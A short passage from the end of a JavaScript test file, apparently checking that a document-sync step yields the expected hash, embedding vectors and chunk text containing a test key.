    expect(synced[0]).toMatchObject({ sha: `sha of ${content}`, vectors: [[1], [1]] });
    expect(synced[0]!.chunks[0]!.text).toContain(KEY);
  });
});
